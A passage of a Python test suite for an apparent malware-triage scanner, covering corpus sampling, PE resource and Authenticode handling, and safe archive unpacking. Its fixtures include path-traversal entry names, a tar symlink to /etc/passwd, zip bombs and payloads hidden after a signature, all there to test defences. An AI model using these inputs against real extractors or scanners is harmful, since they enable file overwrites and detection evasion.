            carriers[path.name] = sum(byte > 127 for byte in raw)

    assert "README.md" in carriers, (
        "the README no longer carries non-ASCII bytes, so the Windows decode "
        "failure this suite exists to prevent can no longer be reproduced")
    # The five bytes cp1252 does not define. A file containing one of these
    # fails loudly on Windows; a file with other non-ASCII bytes decodes into
    # mojibake silently, which is worse.
    undefined = {0x81, 0x8D, 0x8F, 0x90, 0x9D}
    readme = (root / "README.md").read_bytes()
    assert undefined & set(readme), (
        "the README's box-drawing characters are gone, which is fine, but "
        "then this test is pinning a defect that can no longer occur")


# Corpus sources: labelling a directory you already have
#
# The layout tests above cover a corpus somebody assembled. These cover one
# that already exists - a system directory, a package cache - where the
# labels have to be given rather than read off a path, because copying two
# gigabytes of Windows in order to rename its parent folder is a cost this
# tool has no business imposing.


def test_named_directories_carry_the_label_they_are_given(tmp_path):
    ordinary = tmp_path / "System32"
    samples = tmp_path / "zoo"
    for directory in (ordinary, samples):
        (directory / "nested").mkdir(parents=True)
        (directory / "a.bin").write_bytes(b"x")
        (directory / "nested" / "b.bin").write_bytes(b"x")

    found = corpus_module.named_files({"benign": [ordinary], "malicious": [samples]})
    assert sorted((label, path.name) for label, path in found) == [
        ("benign", "a.bin"), ("benign", "b.bin"),
        ("malicious", "a.bin"), ("malicious", "b.bin"),
    ]
    # Nothing about the directory's own name decided that.
    assert "System32" not in {label for label, _ in found}


def test_several_directories_may_share_a_label(tmp_path):
    """System32 and SysWOW64 are one population in two places."""
    for name in ("one", "two"):
        (tmp_path / name).mkdir()
        (tmp_path / name / f"{name}.bin").write_bytes(b"x")
    found = corpus_module.named_files(
        {"benign": [tmp_path / "one", tmp_path / "two"]})
    assert [path.name for _, path in found] == ["one.bin", "two.bin"]


def test_a_label_the_harness_does_not_know_is_refused(tmp_path):
    """`--unknown` cannot reach here from the CLI, but the function is the
    contract and a label invented by a caller would land in a rate table as
    though it meant something."""
    with pytest.raises(ValueError, match="unknown label"):
        corpus_module.named_files({"probably_fine": [tmp_path]})


def test_a_named_directory_that_is_not_one_is_refused(tmp_path):
    (tmp_path / "file.bin").write_bytes(b"x")
    with pytest.raises(NotADirectoryError):
        corpus_module.named_files({"benign": [tmp_path / "file.bin"]})


def test_a_sample_is_capped_per_label_and_not_overall(tmp_path):
    items = ([("benign", tmp_path / f"b{i}") for i in range(50)]
             + [("malicious", tmp_path / f"m{i}") for i in range(3)])
    drawn = corpus_module.sample(items, limit=10)
    counts = collections.Counter(label for label, _ in drawn)
    # Ten of the fifty, and all three of the three: a limit is a ceiling, not
    # a quota, or a small malicious set would be silently discarded.
    assert counts == {"benign": 10, "malicious": 3}


def test_a_sample_is_reproducible_and_not_the_first_n(tmp_path):
    """The first files of a sorted system directory all begin with the same
    letter, and on Windows that is a coherent group rather than an arbitrary
    one: `api-ms-win-*` alone is hundreds of stub DLLs that are nothing like
    the rest of System32."""
    items = [("benign", tmp_path / f"{i:03d}.bin") for i in range(200)]
    first = corpus_module.sample(items, limit=20)
    assert first == corpus_module.sample(items, limit=20), "not reproducible"
    assert first != items[:20], "the sample is just the first twenty"
    assert first == sorted(first), "a sample should still scan in order"
    assert len(set(first)) == 20


def test_a_sample_larger_than_the_corpus_is_the_corpus(tmp_path):
    items = [("benign", tmp_path / "a.bin")]
    assert corpus_module.sample(items, limit=500) == items


def test_a_limit_of_zero_is_refused():
    with pytest.raises(ValueError, match="must be positive"):
        corpus_module.sample([("benign", Path("a"))], limit=0)


def test_a_sampled_result_says_what_it_was_sampled_from(tmp_path):
    """Six months later the JSON is the only thing left, and a rate over 3 of
    8 files is a different claim from a rate over 8."""
    written = write_samples(tmp_path / "files")
    result = corpus_module.scan_files(
        corpus_module.named_files({"benign": [tmp_path / "files"]}), limit=3)

    assert result.files == {"benign": 3}
    assert result.available == {"benign": len(written)}
    assert result.to_dict()["sampled_from"] == {"benign": len(written)}
    assert "sampled from" in corpus_module.render(result)


def test_a_full_run_does_not_claim_to_be_a_sample(tmp_path):
    write_samples(tmp_path / "files")
    result = corpus_module.scan_files(
        corpus_module.named_files({"benign": [tmp_path / "files"]}))
    assert result.available == result.files
    assert "sampled_from" not in result.to_dict()
    assert "sampled from" not in corpus_module.render(result)


def test_scan_corpus_still_takes_a_root(tmp_path):
    """The layout did not go anywhere; it grew an alternative."""
    written = write_samples(tmp_path / "benign")
    result = corpus_module.scan_corpus(tmp_path)
    assert result.files == {"benign": len(written)}


# The same, through the CLI


def test_corpus_command_takes_named_directories(tmp_path, capsys):
    write_samples(tmp_path / "anything")
    code = cli.main(["corpus", "--benign", str(tmp_path / "anything")])
    assert code == cli.EXIT_CLEAN
    assert "gate (medium+)" in capsys.readouterr().out


def test_corpus_command_takes_a_limit(tmp_path, capsys):
    write_samples(tmp_path / "anything")
    cli.main(["corpus", "--benign", str(tmp_path / "anything"), "--limit", "2"])
    out = capsys.readouterr().out
    assert "corpus: 2 benign" in out
    assert "sampled from" in out


def test_corpus_command_refuses_a_root_and_named_directories_together(tmp_path, capsys):
    """They are two ways of saying where the files are, and naming both is
    ambiguous rather than additive."""
    write_samples(tmp_path / "benign")
    code = cli.main(["corpus", str(tmp_path), "--benign", str(tmp_path / "benign"), "-q"])
    assert code == cli.EXIT_USAGE
    assert "not both" in capsys.readouterr().err


def test_corpus_command_refuses_neither(capsys):
    assert cli.main(["corpus", "-q"]) == cli.EXIT_USAGE
    assert "names neither" in capsys.readouterr().err


def test_corpus_command_refuses_a_limit_below_one(tmp_path, capsys):
    write_samples(tmp_path / "anything")
    code = cli.main(["corpus", "--benign", str(tmp_path / "anything"),
                     "--limit", "0", "-q"])
    assert code == cli.EXIT_USAGE
    assert "number of files per label" in capsys.readouterr().err


def test_corpus_command_reports_a_named_directory_that_is_missing(tmp_path, capsys):
    code = cli.main(["corpus", "--benign", str(tmp_path / "nope"), "-q"])
    assert code == cli.EXIT_USAGE
    assert "no such directory" in capsys.readouterr().err


def test_corpus_command_names_the_labels_it_accepts():
    """`--benign` and `--malicious` are generated from LABELS, so a third
    label cannot arrive with a flag missing."""
    parser = cli.build_parser()
    for label in corpus_module.LABELS:
        args = parser.parse_args(["corpus", f"--{label}", "x"])
        assert getattr(args, label) == [Path("x")]


def test_a_symlink_is_not_a_second_file(tmp_path):
    """A denominator that counts one file twice is the one thing a false
    positive rate must not do. This matters most where the harness is now
    pointed: a Windows system directory is full of hard links and reparse
    points, and a Linux `/usr/lib` is mostly symlinks to sonames."""
    directory = tmp_path / "files"
    directory.mkdir()
    real = directory / "libthing.so.1.2.3"
    real.write_bytes(b"MZ" + b"\x00" * 64)
    try:
        (directory / "libthing.so.1").symlink_to(real)
    except OSError:
        pytest.skip("this platform will not create a symlink without privileges")

    found = corpus_module.named_files({"benign": [directory]})
    assert [path.name for _, path in found] == ["libthing.so.1.2.3"]

    result = corpus_module.scan_files(found)
    assert result.files == {"benign": 1}


# Resource-only modules
#
# Measured on Windows, which is the only place this population exists in
# quantity: `no_imports` fired on 17.9% of a System32 sample at medium and was
# the sole cause of flagging on 48 of the 94 files the gate caught. Windows
# ships thousands of resource-only modules - every `en-US\*.mui` is one - and
# a module with no code cannot be a stub that resolves its imports at runtime,
# which is the entire argument `no_imports` makes.


def _resource_only_pe():
    """A module carrying resources and no code, the way Windows ships them."""
    return build_pe(sections=[(".rsrc", SECTION_RDATA, b"\x00" * 0x200)],
                    entry_section=".rsrc", entry_point=0)


@needs_pefile
def test_a_resource_only_module_is_not_a_packed_stub(write):
    report = analyse(write("thing.mui", _resource_only_pe()))
    keys = {f["key"] for f in report.findings}
    assert "no_imports" not in keys
    assert "resource_only_module" in keys


@needs_pefile
def test_a_resource_only_module_says_so_rather_than_saying_nothing(write):
    """Suppressing the finding without reporting the fact would leave the
    absence of every import-derived finding unexplained."""
    report = analyse(write("thing.mui", _resource_only_pe()))
    finding = next(f for f in report.findings if f["key"] == "resource_only_module")
    assert finding["severity"] == "info"
    assert "resources rather than code" in finding["detail"]
    # Info, so it cannot reach the gate on its own.
    assert SEVERITY_RANK[report.severity] < SEVERITY_RANK[cli.GATE_SEVERITY]


@needs_pefile
def test_a_stub_with_code_and_no_imports_is_still_medium(write):
    """The case the finding exists for. An executable section and an entry
    point mean there is something that could resolve imports at runtime, which
    is the whole argument - so the exclusion must not reach it."""
    body = build_pe(sections=[(".text", SECTION_CODE, b"\x90" * 0x180)])
    report = analyse(write("packed.exe", body))
    by_key = {f["key"]: f for f in report.findings}
    assert by_key["no_imports"]["severity"] == "medium"
    assert "resource_only_module" not in by_key


@needs_pefile
def test_an_entry_point_defeats_the_exclusion(write):
    """A module with no executable section but a non-zero entry point is not a
    resource module, it is a malformed one, and hiding `no_imports` behind the
    exclusion would be a way to carry code past the gate."""
    body = build_pe(sections=[(".rsrc", SECTION_RDATA, b"\x00" * 0x200)],
                    entry_section=".rsrc")
    report = analyse(write("odd.dll", body))
    keys = {f["key"] for f in report.findings}
    assert "resource_only_module" not in keys
    assert "no_imports" in keys


@needs_pefile
def test_a_resource_only_module_with_imports_is_ordinary(write):
    """Resources plus an import table is a normal DLL that happens to have no
    code section in this fixture. Nothing about it should be reported."""
    body = build_pe(sections=[(".rsrc", SECTION_RDATA, b"\x00" * 0x200)],
                    imports={"kernel32.dll": ["LoadLibraryA", "GetProcAddress",
                                              "CreateFileW", "WriteFile",
                                              "CloseHandle", "ExitProcess",
                                              "GetLastError"]},
                    entry_section=".rsrc", entry_point=0)
    report = analyse(write("thing.dll", body))
    keys = {f["key"] for f in report.findings}
    assert "no_imports" not in keys and "few_imports" not in keys
    # Still resource-only by shape, and still worth saying.
    assert "resource_only_module" in keys


@needs_pefile
def test_code_without_an_entry_point_is_not_resource_only(write):
    """A DLL with no `DllMain` has an entry point of zero and is entirely
    ordinary. It still carries code, so it is not a resource module, and the
    stub argument still applies to it."""
    body = build_pe(sections=[(".text", SECTION_CODE, b"\x90" * 0x180)],
                    entry_point=0)
    report = analyse(write("nodllmain.dll", body))
    keys = {f["key"] for f in report.findings}
    assert "resource_only_module" not in keys
    assert "no_imports" in keys


# The certificate is not the file's content
#
# Measured over 291 files of `C:\Windows\System32`, holding size constant:
# signed files produced an `entropy_hotspot` six to a hundred times more often
# than unsigned files of the same size, and every signed file under 32 KB
# produced one. A DER-encoded Authenticode blob cannot be anything but high
# entropy and is not part of the mapped image. Scoring it as a hot region
# inside an otherwise quiet file scores the envelope rather than the letter.


def _quiet_signed_pe(blob=None, body=None):
    """A PE whose own bytes are dull and whose signature is not."""
    return build_pe(sections=[(".text", SECTION_CODE, body or bytes(0x2000))],
                    certificate=blob if blob is not None else build_signature(os.urandom(0x1800)))


# v0.7.31: what a certificate table carries after the signature.

from maltriage.pe import signature_extent


def _extent(blob):
    return signature_extent(resources_module.bytes_reader(blob), 0, len(blob))


def test_the_signature_is_as_long_as_its_der_says():
    for size in (0x10, 0x90, 0x1234, 0x12345):
        blob = build_signature(bytes(size), after=b"tag" * 10)
        width = 0 if size < 0x80 else (size.bit_length() + 7) // 8
        assert _extent(blob) == 8 + 2 + width + size


def test_a_signature_that_cannot_be_read_has_no_extent():
    good = build_signature(bytes(0x200))
    assert _extent(good[:11]) is None                               # too short
    assert _extent(good[:8] + b"\x31" + good[9:]) is None            # not a SEQUENCE
    assert _extent(good[:9] + b"\x80" + good[10:]) is None           # indefinite length
    assert _extent(good[:9] + b"\x85" + good[10:]) is None           # length of 5 bytes
    longer = bytearray(good)
    struct.pack_into(">H", longer, 10, 0x2000)                       # DER past the entry
    assert _extent(bytes(longer)) is None
    assert _extent(struct.pack("<I", 0x10000) + good[4:]) is None    # entry past the table


def _signed(after=b"", content=None, code=0x8000):
    return build_pe(sections=[(".text", SECTION_CODE, _quiet(code))],
                    certificate=build_signature(content or os.urandom(0x1800), after=after))


def _after(report):
    return next((f for f in report.findings if f["key"] == "data_after_signature"), None)


@needs_pefile
def test_a_plain_signature_carries_nothing_after_it(write):
    report = analyse(write("a.exe", _signed()))
    assert _after(report) is None
    assert report.data["pe"]["certificate"]["after_signature_bytes"] <= 7
    assert report.data["entropy"]["excluded"]["size"] == 8 + 4 + 0x1800 + 4   # to 8 bytes


@needs_pefile
def test_a_payload_stuffed_after_the_signature_is_scored_and_held(write):
    """Until v0.7.31 the entropy pass skipped the whole certificate table,
    so 128 KiB of random bytes after a real signature raised nothing."""
    report = analyse(write("a.exe", _signed(after=random.Random(5).randbytes(128 * 1024),
                                            code=1 << 20)))
    assert _after(report)["severity"] == "medium"
    assert report.data["pe"]["certificate"]["after_signature_entropy_ratio"] > 0.99
    assert _pe_hotspot(report)["severity"] == "medium"


@needs_pefile
@pytest.mark.parametrize("encoding", ["xor", "base64"])
def test_a_quiet_payload_after_the_signature_is_held_by_its_size(write, encoding):
    plain = _quiet(96 * 1024)
    payload = bytes(b ^ 0x5A for b in plain) if encoding == "xor" else base64.b64encode(plain)
    assert _after(analyse(write("a.exe", _signed(after=payload))))["severity"] == "medium"


@needs_pefile
def test_a_download_tag_after_the_signature_is_low(write):
    report = analyse(write("a.exe", _signed(after=b"Gact2.0Omaha" + b"&appguid=x" * 40)))
    assert _after(report)["severity"] == "low"


@needs_pefile
def test_zero_padding_after_the_signature_is_not_named(write):
    assert _after(analyse(write("a.exe", _signed(after=bytes(512))))) is None


@needs_pefile
def test_a_table_whose_signature_cannot_be_read_is_scored_whole(write):
    """Malformed, it excludes nothing, so making the DER unreadable does not
    buy a payload the old whole-table exclusion."""
    report = analyse(write("a.exe", build_pe(
        sections=[(".text", SECTION_CODE, _quiet(0x8000))],
        certificate=struct.pack("<IHH", 8 + 0x8000, 0x200, 2) + os.urandom(0x8000))))
    assert report.data["entropy"]["excluded"] is None
    assert _pe_hotspot(report)["severity"] == "medium"


@needs_pefile
def test_the_certificate_range_is_found_from_the_header_alone(write):
    blob = build_signature(os.urandom(0x1800))
    body = _quiet_signed_pe(blob=blob)
    found = extractors_module.certificate_range(body, len(body))
    assert found is not None
    offset, length = found
    assert body[offset:offset + length] == blob
    assert offset + length == len(body)


def test_a_file_with_no_signature_has_no_certificate_range():
    body = build_pe(sections=[(".text", SECTION_CODE, bytes(0x400))])
    assert extractors_module.certificate_range(body, len(body)) is None


def test_only_a_pe_has_a_certificate_range():
    for body in (b"", b"MZ", b"\x7fELF" + bytes(64), b"not a pe at all" * 8):
        assert extractors_module.certificate_range(body, len(body)) is None


def test_a_certificate_overlapping_the_image_is_not_believed():
    """The evasion this check exists for. A sample controls the directory, and
    a range covering the whole file would silence the entropy scan over an
    entire packed binary - an exclusion a sample can aim is an evasion. The
    first draft of this rule required only that the range end at the end of
    the file, which `offset 64, length everything` satisfies."""
    body = bytearray(_quiet_signed_pe())
    pe_at = int.from_bytes(body[0x3C:0x40], "little")
    struct.pack_into("<II", body, pe_at + 24 + 96 + 4 * 8, 64, len(body) - 64)
    assert extractors_module.certificate_range(bytes(body), len(body)) is None


def test_a_certificate_that_does_not_end_the_file_is_not_believed():
    """Authenticode puts the table last. Bytes after it mean the range is
    describing something else."""
    body = _quiet_signed_pe() + b"appended"
    assert extractors_module.certificate_range(body, len(body)) is None


def test_a_truncated_header_yields_no_range(write):
    """The section table is what the range is checked against. If the header
    read stopped short of it the check cannot be made, and the safe direction
    to fail in is scoring every byte."""
    body = _quiet_signed_pe()

    # Cut inside the section table, past the directory that makes the claim.
    # A header short enough to lose the directory as well would be refused one
    # step earlier and would not exercise this at all - which is what the
    # first version of this test did.
    pe_at = int.from_bytes(body[0x3C:0x40], "little")
    optional_size = int.from_bytes(body[pe_at + 20:pe_at + 22], "little")
    sections_at = pe_at + 24 + optional_size
    assert extractors_module.certificate_range(body[:sections_at + 20],
                                               len(body)) is None
    # And a cut before the directory, which fails earlier and must also be None.
    assert extractors_module.certificate_range(body[:96], len(body)) is None

    # The pipeline reads at least as far as the furthest signature, so the
    # ones that look past the cut are left out for this test (v0.7.5).
    near = [sig for sig in DEFAULT_CONFIG["signatures"] if sig[0] + len(sig[1]) // 2 <= 100]
    report = analyse(write("signed.exe", body),
                     config={**DEFAULT_CONFIG, "header_bytes": sections_at + 20,
                             "signatures": near})
    assert report.data["entropy"]["excluded"] is None
    assert report.data["entropy"]["bytes_scanned"] == report.size_bytes


@needs_pefile
def test_a_signature_is_not_scored_as_a_hotspot(write):
    report = analyse(write("signed.exe", _quiet_signed_pe()))
    entropy = report.data["entropy"]

    assert entropy["excluded"]["reason"] == "authenticode_certificate"
    assert entropy["excluded"]["size"] == 8 + 4 + 0x1800 + 4   # header, DER header, DER, padding
    assert entropy["bytes_scanned"] == report.size_bytes - (8 + 4 + 0x1800 + 4)
    assert entropy["high_entropy_windows"] == 0
    assert "entropy_hotspot" not in {f["key"] for f in report.findings}


@needs_pefile
def test_the_same_bytes_appended_as_an_overlay_still_score(write):
    """The control. If this did not fire, the test above would be proving that
    a random blob is unremarkable rather than that the exclusion works."""
    blob = os.urandom(0x1800)
    body = build_pe(sections=[(".text", SECTION_CODE, bytes(0x2000))], overlay=blob)
    report = analyse(write("packed.exe", body))

    assert report.data["entropy"]["excluded"] is None
    assert report.data["entropy"]["high_entropy_windows"] > 0
    assert "entropy_hotspot" in {f["key"] for f in report.findings}


@needs_pefile
def test_a_hot_region_inside_a_signed_file_still_fires(write):
    """The exclusion must not blind the finding. A signed binary carrying a
    packed payload in a section is exactly what this tool exists to notice."""
    body = _quiet_signed_pe(body=bytes(0x1000) + os.urandom(0x1800) + bytes(0x1000))
    report = analyse(write("signed-and-packed.exe", body))

    assert report.data["entropy"]["excluded"] is not None
    assert "entropy_hotspot" in {f["key"] for f in report.findings}


@needs_pefile
def test_an_aimed_exclusion_does_not_hide_a_payload(write):
    """End to end, on the evasion: the directory claims the whole file, the
    range is refused, and the payload is scored."""
    body = bytearray(_quiet_signed_pe())
    pe_at = int.from_bytes(body[0x3C:0x40], "little")
    struct.pack_into("<II", body, pe_at + 24 + 96 + 4 * 8, 64, len(body) - 64)
    report = analyse(write("evasive.exe", bytes(body)))

    assert report.data["entropy"]["excluded"] is None
    assert report.data["entropy"]["bytes_scanned"] == report.size_bytes
    assert "entropy_hotspot" in {f["key"] for f in report.findings}


def test_the_entropy_data_says_how_many_bytes_it_scored(write):
    """An entropy figure computed over a different set of bytes than the file
    contains must say so, or it is a number nobody can reproduce."""
    body = build_pe(sections=[(".text", SECTION_CODE, bytes(0x400))])
    data = analyse(write("plain.exe", body)).data["entropy"]
    assert data["bytes_scanned"] == len(body)
    assert data["excluded"] is None


@needs_pefile
def test_the_rendered_report_says_the_signature_was_skipped(write):
    report = analyse(write("signed.exe", _quiet_signed_pe()))
    line = next(l for l in cli.render_human(report).splitlines()
                if l.strip().startswith("entropy"))
    assert "skipping a 6,160B signature" in line


def test_the_rendered_report_is_silent_when_nothing_was_skipped(write):
    report = analyse(write("plain.bin", b"hello world" * 400))
    assert "skipping" not in cli.render_human(report)


def test_no_two_tests_share_a_name():
    """A duplicate name does not collide loudly; the later definition replaces
    the earlier one and the earlier test never runs again. One pair had been
    shadowed since the ELF extractor landed, and the suite reported a pass
    count that counted it once.

    This also covers the helpers: two `_pe_data` definitions would be the same
    silence with a wider blast radius."""
    tree = ast.parse(Path(__file__).read_text(encoding="utf-8"))
    names = [node.name for node in tree.body
             if isinstance(node, (ast.FunctionDef, ast.AsyncFunctionDef))]
    duplicates = {name for name in names if names.count(name) > 1}
    assert not duplicates, f"defined more than once: {sorted(duplicates)}"


# Archive recursion
#
# The first extractor with an attack surface of its own. Every test below is a
# hostile container rather than an awkward one: the entry names, the declared
# sizes, the nesting depth and the compression ratio are all chosen by whoever
# wrote the sample.


def _zip_bytes(entries, compression=zipfile.ZIP_DEFLATED):
    """A ZIP built in memory from (name, content) pairs."""
    buffer = io.BytesIO()
    with zipfile.ZipFile(buffer, "w", compression) as archive:
        for name, content in entries:
            archive.writestr(name, content)
    return buffer.getvalue()


def _tar_bytes(members):
    """A TAR built in memory from (name, content) pairs."""
    buffer = io.BytesIO()
    with tarfile.open(fileobj=buffer, mode="w") as archive:  # binary API
        for name, content in members:
            info = tarfile.TarInfo(name)
            info.size = len(content)
            archive.addfile(info, io.BytesIO(content))
    return buffer.getvalue()


def _archive_data(report):
    return report.data["archive"]


def test_a_zip_is_unpacked_and_its_members_analysed(write):
    body = _zip_bytes([("payload.exe", build_pe(
        sections=[(".text", SECTION_CODE, b"\x90" * 0x400)]))])
    report = analyse(write("bundle.zip", body))

    assert _archive_data(report)["format"] == "zip"
    assert [child.filename for child in report.children] == ["payload.exe"]
    assert report.children[0].data["filetype"]["family"] == "pe"


def test_a_member_says_where_inside_the_container_it_came_from(write):
    body = _zip_bytes([("lib/thing.bin", b"content")])
    report = analyse(write("bundle.zip", body))
    assert report.children[0].path == "bundle.zip!/lib/thing.bin"


def test_a_members_name_is_spelled_by_the_container_not_the_filesystem(write):
    """Forward slashes on every platform, because every format here uses them
    internally and the ZIP specification requires it.

    This failed on Windows and could not fail on Linux: the name was derived
    from the staging path with `relative_to`, so the separator was whichever
    one the scanning machine's filesystem uses, and the same container
    described itself as `lib/thing.bin` or `lib\thing.bin` depending on who
    opened it. The name now comes from the container, which has no opinion
    about the host.
    """
    assert archives_module._inside("lib/thing.bin") == "lib/thing.bin"
    assert archives_module._inside("lib\\thing.bin") == "lib/thing.bin"
    assert archives_module._inside("./lib/thing.bin") == "lib/thing.bin"

    body = _zip_bytes([("lib/deep/thing.bin", b"content"), ("top.bin", b"x")])
    report = analyse(write("bundle.zip", body))
    for child in report.children:
        assert "\\" not in child.path, child.path
    assert {c.path for c in report.children} == {
        "bundle.zip!/lib/deep/thing.bin", "bundle.zip!/top.bin"}


def test_a_child_report_carries_no_temporary_path(write):
    """The staging directory is deleted a moment after the scan, so a real
    path would name a file that no longer exists - and would put the scanning
    machine's temp directory into a report that gets shared."""
    body = _zip_bytes([("thing.bin", b"content")])
    report = analyse(write("bundle.zip", body))
    # The parent's own `path` names the file being scanned, which is the one
    # path a report has always carried and the envelope exists to strip. It is
    # the children that must not acquire a second one.
    rendered = json.dumps(report.to_dict()["children"])
    assert "maltriage-" not in rendered
    assert tempfile.gettempdir() not in rendered
    assert json.loads(rendered)[0]["path"] == "bundle.zip!/thing.bin"


def test_the_staging_directory_does_not_outlive_the_scan(write):
    """Unpacked malware must not be left in the temporary directory of the
    machine that scanned it, including after a failure."""
    before = set(Path(tempfile.gettempdir()).glob("maltriage-*"))
    body = _zip_bytes([("thing.bin", b"content")])
    analyse(write("bundle.zip", body))
    assert set(Path(tempfile.gettempdir()).glob("maltriage-*")) == before


def test_the_report_keeps_no_handle_on_the_staging_directory(write):
    """`staged` and `staging_root` are plumbing between the extractor and the
    pipeline. They name a directory on the scanning machine, so they are
    removed once the walk has used them."""
    body = _zip_bytes([("thing.bin", b"content")])
    data = _archive_data(analyse(write("bundle.zip", body)))
    assert "staged" not in data and "staging_root" not in data
    assert [e["name"] for e in data["entries"]] == ["thing.bin"]


def test_recursion_reaches_a_nested_archive(write):
    inner = _zip_bytes([("payload.exe", build_pe())])
    body = _zip_bytes([("nested.zip", inner)])
    report = analyse(write("outer.zip", body))

    nested = report.children[0]
    assert nested.filename == "nested.zip"
    assert [grandchild.filename for grandchild in nested.children] == ["payload.exe"]


def test_depth_is_bounded_and_the_refusal_is_reported(write):
    """Nesting is unbounded by construction. The limit is not that the walk
    stops, it is that the report says the walk stopped."""
    body = _zip_bytes([("a.bin", b"x")])
    for _ in range(4):
        body = _zip_bytes([("nested.zip", body)])
    report = analyse(write("deep.zip", body),
                     config={**DEFAULT_CONFIG, "archive_max_depth": 2})

    depth, node = 0, report
    while node.children:
        node, depth = node.children[0], depth + 1
    assert depth == 2, depth
    notes = " ".join(_archive_data(node).get("parse_errors") or [])
    assert "depth" in notes and "limit" in notes


def test_an_entry_that_escapes_the_container_is_refused_and_scored(write):
    """`../` in an entry name has no benign reading. It earns high on the
    argument `extension_mismatch` makes: content that lies about what it is
    deserves a human on that alone."""
    body = _zip_bytes([("../escape.txt", b"outside"), ("ok.txt", b"inside")])
    report = analyse(write("bundle.zip", body))

    refused = _archive_data(report)["refused"]
    assert [r["reason"] for r in refused] == ["path escapes the container"]
    traversal = next(f for f in report.findings if f["key"] == "archive_path_traversal")
    assert traversal["severity"] == "high"
    # Its name is refused, and what it is, is looked at (v0.7.42).
    assert [child.filename for child in report.children] == ["escape.txt", "ok.txt"]


def test_no_name_decides_where_a_member_is_written(write, tmp_path, monkeypatch):
    """Whatever it is called, it is one file in a numbered directory of its
    own, inside the one that is deleted."""
    names = ["../a.txt", "..", "/etc/passwd", "C:\\Windows\\x.dll", "\\\\server\\share\\x", "a/../../b", "...", "nul",
             "a.txt:stream", "..\\..\\b.exe", "x/.", "~/.bashrc", "a\nb", " ", "\u202egnp.exe"]
    written, real = [], archives_module._copy_bounded

    def watched(source, target, budget):
        written.append(target.resolve())
        return real(source, target, budget)
    monkeypatch.setattr(archives_module, "_copy_bounded", watched)
    root = tmp_path / "staging"
    root.mkdir()
    report = analyse(write("a.zip", _zip_bytes([(name, b"text") for name in names])),
                     config={**DEFAULT_CONFIG, "archive_staging_dir": str(root)})
    assert len(written) == len(report.children) == len(names)
    for path in written:
        assert path.parents[2] == root.resolve() and re.fullmatch(r"\d{6}", path.parent.name)
    assert not any(root.iterdir())


@pytest.mark.parametrize("name", [
    "../escape.txt",
    "../../../../etc/cron.d/x",
    "/etc/passwd",
    "C:\\Windows\\System32\\drivers\\etc\\hosts",
    "\\\\server\\share\\x",
    "nested/../../escape.txt",
    "nested\\..\\..\\escape.txt",
    "..",
    "",
])
def test_every_spelling_of_escaping_is_refused(tmp_path, name):
    """Mixed separators and Windows spellings, because a check that only asks
    `PurePosixPath` treats `C:\\x` as one relative filename and lets it
    through."""
    assert archives_module.safe_member_path(tmp_path, name) is None


@pytest.mark.parametrize("name", ["a.bin", "lib/a.bin", "lib\\a.bin", "./a.bin"])
def test_an_ordinary_entry_name_is_allowed(tmp_path, name):
    target = archives_module.safe_member_path(tmp_path, name)
    assert target is not None
    assert tmp_path.resolve() in target.parents


def test_a_declared_size_is_never_believed(write):
    """The number a zip bomb lies about. A member is read through a cap, and
    the cap is what ends the read."""
    body = _zip_bytes([("big.bin", b"\x00" * 200_000)])
    report = analyse(write("bundle.zip", body),
                     config={**DEFAULT_CONFIG, "archive_max_member_bytes": 4096})

    entry = _archive_data(report)["entries"][0]
    assert entry["declared_size"] == 200_000
    assert entry["bytes_staged"] == 4096
    assert entry["truncated"] is True
    assert report.children[0].size_bytes == 4096


def test_a_decompression_bomb_is_scored_on_what_it_actually_wrote(write):
    body = _zip_bytes([("bomb.bin", b"\x00" * 8_000_000)])
    report = analyse(write("bomb.zip", body),
                     config={**DEFAULT_CONFIG, "archive_ratio_floor_bytes": 1024})

    ratio = next(f for f in report.findings if f["key"] == "archive_expansion_ratio")
    assert ratio["severity"] == "medium"
    measured = next(e["value"] for e in ratio["evidence"]
                    if e["name"] == "expansion_ratio")
    assert measured > 200


def test_a_small_file_that_compresses_well_is_not_a_bomb(write):
    """A 4 KB text file compressing 500:1 is a text file. The floor exists so
    the ratio is only judged where it means something."""
    body = _zip_bytes([("notes.txt", b"a" * 4096)])
    report = analyse(write("notes.zip", body))
    assert "archive_expansion_ratio" not in {f["key"] for f in report.findings}


def test_the_budget_is_shared_by_the_whole_tree(write):
    """A thousand archives of a thousand entries is the same attack as one
    enormous member, and a limit that resets per container does not see it."""
    inner = _zip_bytes([(f"m{i}.bin", b"x") for i in range(10)])
    body = _zip_bytes([(f"n{i}.zip", inner) for i in range(10)])
    report = analyse(write("many.zip", body),
                     config={**DEFAULT_CONFIG, "archive_max_entries": 15})

    staged = len(report.children) + sum(len(c.children) for c in report.children)
    assert staged <= 15, staged
    notes = json.dumps(report.to_dict())
    assert "entry limit" in notes


def test_an_encrypted_member_is_reported_and_not_attempted(write):
    buffer = io.BytesIO()
    with zipfile.ZipFile(buffer, "w") as archive:
        archive.writestr("secret.bin", b"content")
    raw = bytearray(buffer.getvalue())
    # Set the encryption flag in both the local header and the central
    # directory, which is what a real encrypted entry carries.
    for marker in (b"PK\x03\x04", b"PK\x01\x02"):
        at = raw.find(marker)
        flag_at = at + 6 if marker == b"PK\x03\x04" else at + 8
        raw[flag_at] |= 0x01
    report = analyse(write("locked.zip", bytes(raw)))

    assert _archive_data(report)["encrypted_members"] == 1
    finding = next(f for f in report.findings if f["key"] == "archive_encrypted")
    assert finding["severity"] == "low"
    assert report.children == []


def test_a_tar_link_entry_is_named_and_not_followed(write):
    """A symlink entry writes outside the staging directory without any `..`
    appearing in a name."""
    buffer = io.BytesIO()
    with tarfile.open(fileobj=buffer, mode="w") as archive:  # binary API
        info = tarfile.TarInfo("escape")
        info.type = tarfile.SYMTYPE
        info.linkname = "/etc/passwd"
        archive.addfile(info)
        payload = b"ordinary"
        member = tarfile.TarInfo("ok.txt")
        member.size = len(payload)
        archive.addfile(member, io.BytesIO(payload))
    report = analyse(write("bundle.tar", buffer.getvalue()))

    assert [r["reason"] for r in _archive_data(report)["refused"]] == ["link entry"]
    assert [child.filename for child in report.children] == ["ok.txt"]
    assert "archive_link_entry" in {f["key"] for f in report.findings}


def test_a_tar_is_recognised_by_its_magic_rather_than_its_extension(write):
    body = _tar_bytes([("payload.bin", b"content")])
    report = analyse(write("bundle.unknown", body))
    assert report.data["filetype"]["family"] == "tar"
    assert [child.filename for child in report.children] == ["payload.bin"]


def test_a_gzip_stream_is_one_member(write):
    inner = build_pe()
    body = gzip.compress(inner)
    report = analyse(write("payload.gz", body))

    assert _archive_data(report)["member_count"] == 1
    assert report.children[0].data["filetype"]["family"] == "pe"


def test_a_format_that_is_not_opened_says_so(write):
    """Recognised and not opened. The absence of member analysis gets a reason
    rather than looking like an archive with nothing in it."""
